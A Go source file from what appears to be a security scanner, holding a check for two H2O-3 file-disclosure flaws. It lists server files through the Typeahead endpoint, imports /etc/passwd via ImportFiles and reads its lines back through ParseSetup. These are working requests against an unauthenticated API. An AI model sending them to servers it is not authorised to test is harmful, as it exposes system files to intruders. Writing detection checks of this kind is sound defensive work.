package apps

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"slices"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(H2O{}) }

const (
	ruleH2OLookup = "app.h2o.cve-2024-5550"
	ruleH2OImport = "app.h2o.cve-2023-6038"
)

// H2O checks H2O-3 (its REST API, no authentication as it ships) for
// CVE-2024-5550: its Typeahead lists the server's files by any path, for
// anyone (every release); and CVE-2023-6038 (through 3.40.0.4): it imports
// any file of the server's as a frame, whose first lines its parse setup
// returns.
//
// On H2O (/3/Cloud names its version), it looks up /etc/pass with
// Typeahead (/etc/passwd among the matches is CVE-2024-5550), then imports
// /etc/passwd and asks the parse setup for its preview: the root line is
// CVE-2023-6038. The frame the import made is deleted after. Reads only,
// on disk; the frame lives in memory.
type H2O struct{}

func (H2O) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.h2o",
		Name: "H2O-3 file lookup and read (CVE-2024-5550, CVE-2023-6038)",
		Description: "On H2O-3, looks the server's files up with Typeahead (/etc/passwd found) and imports /etc/passwd " +
			"to read its first lines through the parse setup (deleting the frame after): anyone reads the server's files.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "h2o", "java", "ai", "information-disclosure"},
		Rules:         []string{ruleH2OLookup, ruleH2OImport},
	}
}

func (H2O) Run(ctx context.Context, env *engine.Env) error {
	cloud, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/3/Cloud"}).String())
	if err != nil || cloud.Response.StatusCode != http.StatusOK {
		return nil
	}
	var c struct {
		Version string `json:"version"`
		Name    string `json:"cloud_name"`
	}
	if json.Unmarshal(cloud.Body, &c) != nil || c.Version == "" || c.Name == "" {
		return nil // not H2O
	}
	lookup := env.Target.ResolveReference(&url.URL{Path: "/3/Typeahead/files", RawQuery: "src=%2Fetc%2Fpass&limit=10"}).String()
	if ex, err := env.HTTP.Get(ctx, lookup); err == nil && ex.Response.StatusCode == http.StatusOK {
		var t struct {
			Matches []string `json:"matches"`
		}
		if json.Unmarshal(ex.Body, &t) == nil && slices.Contains(t.Matches, "/etc/passwd") {
			ev := ex.Evidence()
			ev.Highlight = "/etc/passwd"
			ev.Data = map[string]string{"version": c.Version, "shown": "Typeahead listed the server's files by path (/etc/passwd for /etc/pass)"}
			env.Emit(finding.Finding{RuleID: ruleH2OLookup, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: lookup, Method: http.MethodGet, Parameter: "src", ParameterIn: "query"}, Evidence: ev})
		}
	}
	if f := h2oImport(ctx, env, c.Version); f != nil {
		env.Emit(*f)
	}
	return nil
}

// h2oImport imports /etc/passwd, reads its preview, and deletes the frame.
func h2oImport(ctx context.Context, env *engine.Env, version string) *finding.Finding {
	imp := env.Target.ResolveReference(&url.URL{Path: "/3/ImportFiles", RawQuery: "path=%2Fetc%2Fpasswd"}).String()
	ex, err := env.HTTP.Get(ctx, imp)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	var r struct {
		Frames []string `json:"destination_frames"`
	}
	if json.Unmarshal(ex.Body, &r) != nil || len(r.Frames) == 0 {
		return nil
	}
	frame := r.Frames[0]
	defer func() {
		// The frame's name escaped once (it holds "://"), in the path as is.
		del := env.Target.ResolveReference(&url.URL{Path: "/"}).String() + "3/Frames/" + url.PathEscape(frame)
		req, err := http.NewRequestWithContext(context.WithoutCancel(ctx), http.MethodDelete, del, nil)
		if err == nil {
			_, _ = env.HTTP.Do(req)
		}
	}()
	form := url.Values{"source_frames": {`["` + frame + `"]`}}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, env.Target.ResolveReference(&url.URL{Path: "/3/ParseSetup"}).String(),
		strings.NewReader(form.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	setup, err := env.HTTP.Do(req)
	if err != nil || setup.Response.StatusCode != http.StatusOK {
		return nil
	}
	var p struct {
		Data [][]string `json:"data"`
	}
	if json.Unmarshal(setup.Body, &p) != nil {
		return nil
	}
	root := ""
	for _, row := range p.Data {
		if len(row) > 0 && passwdLine.MatchString(row[0]) {
			root = row[0]
			break
		}
	}
	if root == "" {
		return nil
	}
	ev := setup.Evidence()
	ev.Payload = "ImportFiles?path=/etc/passwd, then ParseSetup"
	ev.Highlight = root
	ev.Related = append(ev.Related, ex.Exchange("The import of /etc/passwd"))
	ev.Data = map[string]string{"version": version, "frame": frame + " (deleted after)",
		"shown": "H2O imported /etc/passwd as a frame and its parse setup returned the file's first lines"}
	return &finding.Finding{RuleID: ruleH2OImport, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: imp, Method: http.MethodGet, Parameter: "path", ParameterIn: "query"}, Evidence: ev}
}
